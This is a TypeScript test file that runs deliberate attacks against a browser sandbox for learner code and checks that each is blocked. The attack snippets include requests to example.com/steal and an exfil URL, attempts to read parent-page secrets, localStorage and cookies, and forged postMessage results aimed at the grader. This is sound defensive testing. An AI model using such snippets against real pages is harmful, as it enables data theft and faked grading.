import { navigationLockdownActive, runSandbox, type RunOpts, type RunResult } from './sandbox'
import type { JsSource } from './types'

// Deliberate ATTACKS against the sandbox. They run in a REAL browser (see scripts/browser-selftest-js.mjs); jsdom cannot prove any of this.
// A case passes when `verify` returns no problems. Each case states the attack and the property that must hold.
export interface AttackCase { id: string; attack: string; src: Partial<JsSource>; opts?: RunOpts; verify: (r: RunResult, ctx: Ctx) => string[] }
export interface Ctx { ticks: number; frames: number; secret: string; frame?: HTMLIFrameElement | null; url: string }
export interface AttackReport { id: string; attack: string; passed: boolean; problems: string[]; status: string; ms: number }
export interface SecurityReport { ok: boolean; userAgent: string; lockdown: boolean; cases: AttackReport[] }

const SECRET = 'TOP-SECRET-' + Math.random().toString(36).slice(2)
const has = (r: RunResult, s: string) => r.logs.some((l) => l.t.includes(s))
const lacks = (r: RunResult, s: string) => !r.logs.some((l) => l.t.includes(s)) && !r.errors.some((e) => e.includes(s))
const expectStatus = (r: RunResult, ...ok: string[]) => (ok.includes(r.status) ? [] : [`status was "${r.status}", expected ${ok.join(' or ')}`])

export const ATTACKS: AttackCase[] = [
  { id: 'loop-top-level', attack: 'infinite loop at the top level (blocks the frame forever)', src: { js: 'while (true) {}' }, opts: { timeoutMs: 1500 },
    verify: (r, c) => [...expectStatus(r, 'no-result', 'timeout'), ...(c.ticks >= 10 ? [] : [`parent page was blocked: only ${c.ticks} heartbeat ticks in the run window`]), ...(c.frames === 0 ? [] : [`${c.frames} frame(s) still in the document after termination`])] },
  { id: 'loop-logging', attack: 'infinite loop that prints forever (output + CPU exhaustion)', src: { js: 'for (;;) { console.log("x".repeat(500)) }' }, opts: { timeoutMs: 1500 },
    verify: (r, c) => [...expectStatus(r, 'no-result', 'timeout'), ...(c.ticks >= 10 ? [] : ['parent page was blocked']), ...(c.frames === 0 ? [] : ['frame not removed'])] },
  { id: 'log-flood', attack: '30,000 large console.log calls in a finite loop (output flooding)', src: { js: 'for (let i = 0; i < 30000; i++) console.log("y".repeat(1000))\nconsole.log("end")' }, opts: { timeoutMs: 12000 },
    verify: (r) => [...expectStatus(r, 'ok'), ...(r.logs.length <= 300 ? [] : [`${r.logs.length} lines kept, limit is 300`]), ...(r.logs.reduce((n, l) => n + l.t.length, 0) <= 21000 ? [] : ['character limit exceeded']), ...(r.truncated ? [] : ['truncation flag not set'])] },
  { id: 'deep-recursion', attack: 'unbounded recursion (stack exhaustion)', src: { js: 'function f() { return f() + 1 }\nf()' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(r.errors.some((e) => /call stack/i.test(e)) ? [] : ['no stack overflow error was reported to the learner'])] },
  { id: 'huge-allocation', attack: 'request an impossible allocation', src: { js: 'try { "x".repeat(2 ** 31) } catch (e) { console.log("blocked:" + e.name) }' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(has(r, 'blocked:RangeError') ? [] : ['RangeError expected'])] },
  { id: 'read-parent', attack: 'read the app page DOM, globals and storage through window.parent / window.top', src: { js:
      'const out = []\nfor (const w of ["parent", "top"]) {\n  try { out.push(w + " doc=" + window[w].document.title) } catch (e) { out.push(w + " doc blocked:" + e.name) }\n  try { out.push(w + " secret=" + window[w].__DM_SECRET__) } catch (e) { out.push(w + " secret blocked:" + e.name) }\n  try { out.push(w + " ls=" + window[w].localStorage.getItem("dm.secret")) } catch (e) { out.push(w + " ls blocked:" + e.name) }\n}\nconsole.log(out.join("|"))' },
    verify: (r, c) => [...expectStatus(r, 'ok'), ...(lacks(r, c.secret) ? [] : ['SECRET LEAKED into the sandbox output']), ...(has(r, 'blocked:SecurityError') ? [] : ['cross-origin access was not blocked with SecurityError'])] },
  { id: 'own-storage', attack: 'read the app\'s localStorage / cookies / IndexedDB from inside the frame', src: { js:
      'const out = []\ntry { out.push("ls=" + localStorage.getItem("dm.secret")) } catch (e) { out.push("ls blocked:" + e.name) }\ntry { out.push("cookie=[" + document.cookie + "]") } catch (e) { out.push("cookie blocked:" + e.name) }\ntry { indexedDB.open("x"); out.push("idb opened") } catch (e) { out.push("idb blocked:" + e.name) }\ntry { out.push("sw=" + typeof navigator.serviceWorker) } catch (e) { out.push("sw blocked:" + e.name) }\nconsole.log(out.join("|"))' },
    verify: (r, c) => [...expectStatus(r, 'ok'), ...(lacks(r, c.secret) ? [] : ['SECRET LEAKED']), ...(has(r, 'ls=null') ? [] : ['frame saw a non-empty localStorage']), ...(has(r, 'cookie=[]') || has(r, 'cookie blocked') ? [] : ['cookie readable'])] },
  { id: 'network-fetch-xhr-ws', attack: 'fetch / XMLHttpRequest / WebSocket / sendBeacon to an external host', src: { js: "(async () => {\nconst out = []\nconst res = await fetch(\"https://example.com/steal\")\nout.push(\"fetch=\" + res.status + \" mock=\" + ((await res.text()).includes(\"mock server\")))\ntry { const x = new XMLHttpRequest(); x.open(\"GET\", \"https://example.com/x\"); x.send(); out.push(\"xhr sent\") } catch (e) { out.push(\"xhr blocked:\" + e.name) }\ntry { new WebSocket(\"wss://example.com/ws\"); out.push(\"ws created\") } catch (e) { out.push(\"ws blocked:\" + e.name) }\nout.push(\"beacon=\" + navigator.sendBeacon(\"https://example.com/b\", \"x\"))\nconsole.log(out.join(\"|\"))\n})()" },
    verify: (r) => [...expectStatus(r, 'ok'), ...(has(r, 'fetch=404 mock=true') ? [] : ['fetch did not go to the mock server']), ...(r.violations.some((v) => v.startsWith('connect-src')) ? [] : ['no connect-src CSP violation recorded'])] },
  { id: 'network-resources', attack: 'external image, script and stylesheet in the learner HTML', src: { html: '<img src="https://example.com/pixel.png"><script src="https://example.com/evil.js"></script><link rel="stylesheet" href="https://example.com/evil.css"><p id="p">hi</p>', js: 'console.log("ran")' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(['img-src', 'script-src', 'style-src'].filter((d) => !r.violations.some((v) => v.startsWith(d))).map((d) => `no ${d} violation: external resource was not blocked`))] },
  { id: 'eval-and-function', attack: 'eval() and new Function() (code injection)', src: { js: 'const out = []\ntry { out.push("eval=" + eval("1+1")) } catch (e) { out.push("eval blocked:" + e.name) }\ntry { out.push("fn=" + new Function("return 2")()) } catch (e) { out.push("fn blocked:" + e.name) }\nconsole.log(out.join("|"))' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(has(r, 'eval blocked:EvalError') && has(r, 'fn blocked:EvalError') ? [] : ['eval / Function were not blocked'])] },
  { id: 'nav-location', attack: 'navigate the frame to an external site with location.href', src: { js: 'setTimeout(() => { location.href = "https://example.com/?exfil=1" }, 0)' }, opts: { timeoutMs: 3000 },
    verify: (r, c) => [...expectStatus(r, 'navigation', 'ok'), ...(c.url === location.href ? [] : ['parent URL changed'])] },
  { id: 'nav-meta-refresh', attack: 'meta refresh in the learner HTML', src: { html: '<meta http-equiv="refresh" content="0;url=https://example.com/">', js: 'console.log("ran")' }, opts: { timeoutMs: 3000 },
    verify: (r, c) => [...expectStatus(r, 'navigation', 'ok'), ...(c.url === location.href ? [] : ['parent URL changed'])] },
  { id: 'nav-top', attack: 'navigate the whole app with window.top.location', src: { js: 'try { top.location.href = "https://example.com/" ; console.log("assigned") } catch (e) { console.log("blocked:" + e.name) }' }, opts: { timeoutMs: 2500 },
    verify: (_r, c) => [...(c.url === location.href ? [] : ['PARENT NAVIGATED AWAY'])] },
  { id: 'popup-download-modal', attack: 'window.open, forced download, alert/confirm/prompt', src: { js: 'const w = window.open("https://example.com/", "_blank")\nconsole.log("open=" + w)\nconst a = document.createElement("a"); a.href = "data:text/plain,hi"; a.download = "x.txt"; a.click()\nalert("hello"); console.log("confirm=" + confirm("sure?"))' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(has(r, 'open=null') ? [] : ['window.open returned a window']), ...(has(r, 'alert blocked') ? [] : ['alert was not intercepted'])] },
  { id: 'worker', attack: 'spawn a Web Worker (a way to run code outside the harness)', src: { js: 'try { const w = new Worker("data:text/javascript,postMessage(1)"); console.log("worker created") } catch (e) { console.log("worker blocked:" + e.name) }' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(has(r, 'worker blocked') || r.violations.some((v) => v.startsWith('worker-src')) ? [] : ['worker was created without any CSP violation'])] },
  { id: 'message-forgery', attack: 'forge result messages and flood the parent with postMessage', src: { js: 'for (let i = 0; i < 400; i++) parent.postMessage({ type: "done", token: "guess" + i, checks: [{ id: "c", passed: true }] }, "*")' }, opts: { checks: [{ id: 'c', label: { en: '', hi: '' }, hint: { en: '', hi: '' }, test: 'return false' }], timeoutMs: 3000 },
    verify: (r) => [...(r.checks.some((c) => c.passed) ? ['a FORGED passing result was accepted'] : []), ...expectStatus(r, 'flood', 'ok')] },
  { id: 'checks-read-learner-code', attack: 'a check must fail when the learner function is wrong (no false positive)', src: { js: 'function add(a, b) { return a - b }' }, opts: { checks: [{ id: 'add', label: { en: '', hi: '' }, hint: { en: '', hi: '' }, test: 'return t.eq([add(2,3), add(10,5), add(0,0)], [5,15,0])' }] },
    verify: (r) => [...expectStatus(r, 'ok'), ...(r.checks[0]?.passed === false ? [] : ['a wrong function passed the check'])] },
  { id: 'checks-pass-valid', attack: 'a check passes for a correct but differently written function', src: { js: 'const add = (...n) => n.reduce((s, x) => s + x, 0)' }, opts: { checks: [{ id: 'add', label: { en: '', hi: '' }, hint: { en: '', hi: '' }, test: 'return t.eq([add(2,3), add(10,5), add(0,0)], [5,15,0])' }] },
    verify: (r) => [...expectStatus(r, 'ok'), ...(r.checks[0]?.passed === true ? [] : ['a valid solution failed the check'])] },
  { id: 'uncaught-error', attack: 'uncaught exception is reported to the learner, not swallowed', src: { js: 'throw new Error("boom")' },
    verify: (r) => [...expectStatus(r, 'ok'), ...(r.errors.some((e) => e.includes('boom')) ? [] : ['error not reported'])] },
]

export async function runSecurityTests(): Promise<SecurityReport> {
  ;(window as unknown as { __DM_SECRET__: string }).__DM_SECRET__ = SECRET
  try { localStorage.setItem('dm.secret', SECRET) } catch { /* ignore */ }
  const cases: AttackReport[] = []
  const base: JsSource = { html: '', css: '', js: '' }

  // The sandbox attribute is checked on a real frame: only allow-scripts, and the parent cannot reach into it.
  const attr = await new Promise<string[]>((resolve) => {
    const problems: string[] = []
    void runSandbox({ ...base, js: 'console.log(1)' }, {
      onFrame: (f) => {
        if (f.getAttribute('sandbox') !== 'allow-scripts') problems.push(`sandbox attribute is "${f.getAttribute('sandbox')}"`)
        setTimeout(() => { try { if (f.contentDocument) problems.push('parent can read the frame document (not an opaque origin)') } catch { /* SecurityError is the expected outcome */ } resolve(problems) }, 400)
      },
    })
  })
  cases.push({ id: 'frame-attributes', attack: 'frame must be sandbox="allow-scripts" only, with an opaque origin', passed: attr.length === 0, problems: attr, status: 'n/a', ms: 0 })
  const lockdown = navigationLockdownActive()
  cases.push({ id: 'navigation-lockdown', attack: 'app page carries a frame-src policy that blocks external navigation', passed: lockdown, problems: lockdown ? [] : ['no frame-src CSP meta on the app page'], status: 'n/a', ms: 0 })

  for (const c of ATTACKS) {
    let ticks = 0
    const timer = setInterval(() => ticks++, 50)
    const url = location.href
    let res: RunResult
    try { res = await runSandbox({ ...base, ...c.src }, c.opts ?? {}) } catch (e) { clearInterval(timer); cases.push({ id: c.id, attack: c.attack, passed: false, problems: [`runner threw: ${(e as Error).message}`], status: 'threw', ms: 0 }); continue }
    clearInterval(timer)
    await new Promise((r) => setTimeout(r, 400))
    const frames = document.querySelectorAll('iframe[title="Hidden check frame"], iframe[title="Live preview of your code"]').length
    const problems = c.verify(res, { ticks, frames, secret: SECRET, url })
    cases.push({ id: c.id, attack: c.attack, passed: problems.length === 0, problems, status: res.status, ms: Math.round(res.ms) })
  }
  return { ok: cases.every((x) => x.passed), userAgent: navigator.userAgent, lockdown, cases }
}
